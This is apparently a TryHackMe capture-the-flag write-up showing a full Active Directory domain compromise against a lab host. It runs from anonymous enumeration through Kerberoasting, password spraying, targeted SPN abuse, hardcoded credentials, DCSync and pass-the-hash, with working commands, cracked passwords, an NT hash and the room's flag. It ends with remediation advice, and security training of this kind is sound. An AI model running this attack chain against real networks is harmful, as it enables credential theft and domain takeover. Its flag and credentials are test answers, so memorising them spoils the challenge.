# Operation Endgame CTF — Full Walkthrough

> **Room:** https://tryhackme.com/room/operationendgame
> **Platform:** TryHackMe
> **Category:** Active Directory (red team) — full domain compromise
> **Difficulty:** Hard
> **Target:** `10.49.149.13` (DC `ad.thm.local`, domain `thm.local`, Windows Server 2019)
> **Flag:** `THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}`

> [!note] Scenario
> "Sneaky Viper" (black-hat crew) are the target. Starting with **zero credentials**, the
> objective is to fully compromise the `thm.local` domain and read the flag from the DC.

---

## Answer (Spoiler)

```
THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}
```

Verified live: full chain executed and `flag.txt.txt` pulled from
`C:\Users\Administrator\Desktop\` on the DC.

---

## Attack Path (overview)

```
Anonymous
  ├─ Null LDAP/SMB session            -> 300+ domain users enumerated
  ├─ AS-REP roast (5 accounts)        -> hashes uncrackable (dead end)
  ├─ Kerberoast via Guest (blank pw)  -> CODY_ROY : MKO)mko0
  ├─ Password spray                   -> ZACHARY_HUNT reuses MKO)mko0
  ├─ BloodHound: ZACHARY_HUNT -GenericWrite-> JERRI_LANCASTER
  │              JERRI_LANCASTER -AddSelf/WriteOwner-> READER ADMINS
  ├─ Targeted Kerberoast (set fake SPN) -> JERRI_LANCASTER : lovinlife!
  ├─ Reader Admins -> read C:\Scripts\syncer.ps1 -> SANFORD_DAUGHERTY : RESET_ASAP123
  ├─ SANFORD_DAUGHERTY is Domain Admin
  ├─ secretsdump -just-dc-ntlm         -> Administrator NT hash
  └─ PTH -> C$ -> flag.txt.txt         -> FLAG
```

---

## 1. Reconnaissance

```bash
nmap -Pn -p- --min-rate 3000 10.49.149.13
nmap -Pn -sV -sC -p 53,88,135,139,389,445,464,593,636,3268,3389,9389,47001 10.49.149.13
```

Key results:

| Field | Value |
|-------|-------|
| Domain | `thm.local` (NetBIOS `THM`) |
| FQDN | `ad.thm.local` |
| OS | Windows Server 2019 (Build 17763) |
| SMB signing | **Required** (no NTLM relay) |
| Null session | Allowed (anonymous enum) |

Ports 80/443 expose IIS (unusual for a DC, but a dead end here).

---

## 2. Enumeration (no creds needed)

Anonymous LDAP bind dumps the entire directory:

```bash
ldapsearch -x -H ldap://10.49.149.13 -s base -b "" defaultNamingContext
ldapsearch -x -H ldap://10.49.149.13 -b "DC=thm,DC=local" "(objectClass=user)" sAMAccountName description servicePrincipalName userAccountControl > ldap_users.txt
```

Findings:

- **~332 user accounts**, descriptions = "Tier 1 User" (no plaintext creds in this instance).
- Users with SPN (Kerberoastable): **`CODY_ROY` → `HTTP/server.secure.com`**
- Users with `DONT_REQ_PREAUTH` (AS-REP roastable):
  `SHELLEY_BEARD`, `ISIAH_WALKER`, `QUEEN_GARNER`, `PHYLLIS_MCCOY`, `MAXINE_FREEMAN`

Also RID-brute via SMB for the full list:

```bash
crackmapexec smb 10.49.149.13 -u '' -p '' --rid-brute | grep SidTypeUser | awk -F'\' '{print $2}' | awk '{print $1}' > realusers.txt
```

> **Mindset:** null/guest access + anonymous LDAP is the whole foothold here. No creds yet.
> Build the complete username list first — everything downstream needs it (spray, roast).

---

## 3. AS-REP Roasting — dead end

```bash
impacket-GetNPUsers -dc-ip 10.49.149.13 -no-pass -usersfile realusers.txt thm.local/
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt --force
```

5 hashes obtained, **none cracked** with rockyou. Pivot.

> **Mindset:** not every roast pays off. Note the finding (security debt) and move on — the
> `Guest` account is the opening.

---

## 4. Kerberoasting via Guest (blank password) — initial access

`Guest` requires no password. Authenticate with it and request service tickets:

```bash
printf '\n' | impacket-GetUserSPNs -dc-ip 10.49.149.13 -request "thm.local/Guest" -outputfile kerb.txt
john --wordlist=/usr/share/wordlists/rockyou.txt kerb.txt
```

```
HTTP/server.secure.com  CODY_ROY   CN=Remote Desktop Users,CN=Builtin,DC=thm,DC=local
```

Cracked: **`CODY_ROY : MKO)mko0`** ✅ (verified live)

> **Mindset:** a blank-password `Guest` account + a user holding an SPN = Kerberoast without
> needing a single real credential. This is the initial foothold.

RDP in:

```bash
xfreerdp /v:10.49.149.13 /u:CODY_ROY /p:'MKO)mko0' /dynamic-resolution /cert:ignore
```

---

## 5. Password Spray + BloodHound

Spray the cracked password across the user list — password reuse abounds:

```bash
crackmapexec smb 10.49.149.13 -u realusers.txt -p 'MKO)mko0' --continue-on-success | grep '+'
```

Reuse found: **`ZACHARY_HUNT : MKO)mko0`**.

Collect AD data and visualise privilege paths:

```bash
bloodhound-python -u CODY_ROY -p 'MKO)mko0' -d thm.local -ns 10.49.149.13 -c All --zip
```

Attack path in BloodHound:

```
ZACHARY_HUNT  --[GenericWrite]-->  JERRI_LANCASTER
JERRI_LANCASTER --[AddSelf]-->    READER ADMINS
JERRI_LANCASTER --[WriteOwner]--> READER ADMINS
```

> **Mindset:** `GenericWrite` over a user lets you write **any** attribute — including
> `servicePrincipalName`. That turns a normal user into a Kerberoastable one.

---

## 6. Targeted Kerberoasting — JERRI_LANCASTER

**Step 1 — set a fake SPN** (as `ZACHARY_HUNT`, abusing `GenericWrite`):

```bash
bloodyAD -u ZACHARY_HUNT -p 'MKO)mko0' -d thm.local --host 10.49.149.13 --dc-ip 10.49.149.13 \
  set object JERRI_LANCASTER serviceprincipalName -v 'http/fake.thm.local'
```

**Step 2 — request the TGS and crack:**

```bash
impacket-GetUserSPNs -dc-ip 10.49.149.13 "thm.local/ZACHARY_HUNT:MKO)mko0" -request -outputfile jerri.txt
john --wordlist=/usr/share/wordlists/rockyou.txt jerri.txt
```

**`JERRI_LANCASTER : lovinlife!`** ✅

RDP as JERRI (member of **Reader Admins**):

```bash
xfreerdp /v:10.49.149.13 /u:JERRI_LANCASTER /p:'lovinlife!' /dynamic-resolution /cert:ignore
```

---

## 7. Hardcoded Domain-Admin credentials

`Reader Admins` can read `C:\Scripts\`. The automation script leaks a Domain Admin:

```powershell
# C:\Scripts\syncer.ps1
Import-Module ActiveDirectory
$Username   = "SANFORD_DAUGHERTY"
$Password   = ConvertTo-SecureString "RESET_ASAP123" -AsPlainText -Force
$Credential = New-Object System.Management.Automation.PSCredential($Username, $Password)
Sync-ADObject -Object "DC=thm,DC=local" -Source "ad.thm.local" -Destination "ad2.thm.local" -Credential $Credential
```

**`SANFORD_DAUGHERTY : RESET_ASAP123`** — and BloodHound shows this user is a member of
**Domain Admins**.

> **Mindset:** always hack the filesystem. Automated scripts on a DC are a recurring source
> of plaintext privileged credentials.

---

## 8. Domain Compromise

Confirm DA (the `(Pwn3d!)` marker):

```bash
crackmapexec smb 10.49.149.13 -u SANFORD_DAUGHERTY -p 'RESET_ASAP123'
```

Dump the domain with DCSync:

```bash
impacket-secretsdump -just-dc-ntlm "thm.local/SANFORD_DAUGHERTY:RESET_ASAP123@10.49.149.13"
```

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:e599bf2fe56d6a21b3a5487bb4761d1b:::
```

Pass-the-Hash to `C$` (avoids dropping an exe that AV may catch):

```bash
smbclient "//10.49.149.13/C\$" -U administrator --pw-nt-hash e599bf2fe56d6a21b3a5487bb4761d1b \
  -c 'get "Users\Administrator\Desktop\flag.txt.txt" /tmp/flag.txt'
cat /tmp/flag.txt
```

```
THM{INFILTRATION_COMPLETE_OUR_COMMAND_OVER_NETWORK_ASSERTS}
```

---

## 9. Credentials Harvested Along the Way

| User | Secret | Method |
|------|--------|--------|
| `CODY_ROY` | `MKO)mko0` | Kerberoast (Guest) + john |
| `ZACHARY_HUNT` | `MKO)mko0` | Password spray (reuse) |
| `JERRI_LANCASTER` | `lovinlife!` | Targeted Kerberoast (GenericWrite) |
| `SANFORD_DAUGHERTY` | `RESET_ASAP123` | Hardcoded in `C:\Scripts\syncer.ps1` |
| `Administrator` | NT `e599bf2fe56d6a21b3a5487bb4761d1b` | secretsdump (DCSync) |

---

## 10. Lessons Learned / Remediation

- **Null/anonymous access must be disabled** on SMB and LDAP — it handed us the whole user list.
- **Disable/restrict the Guest account**; a blank-password account enabled unauthenticated Kerberoasting.
- **AS-REP roastable accounts** (no preauth) should be fixed; they were a dead end here but are still a finding.
- **Password reuse is fatal** — one cracked password (`MKO)mko0`) mapped to a second account.
- **Audit ACLs/DACLs** (`GenericWrite`) — it enables targeted Kerberoasting (set an SPN on a user then roast).
- **Never hardcode credentials in scripts**, especially on a DC (`syncer.ps1` → Domain Admin).
- **Enable SMB signing/lock down shares**, monitor DCSync (`4662`), and enforce Least Privilege
  (why did a `Reader Admins` user have read of a script containing DA creds?).

### MITRE ATT&CK mapping

| Technique | ID |
|-----------|----|
| Account Discovery (LDAP/SMB) | T1087 |
| Kerberoasting | T1558.003 |
| AS-REP Roasting | T1558.004 |
| Password Spraying | T1110.003 |
| Account Manipulation (SPN) | T1098 |
| Credentials in Files | T1552.001 |
| OS Credential Dumping (NTDS/DCSync) | T1003.003 / T1003.006 |
| Pass the Hash | T1550.002 |
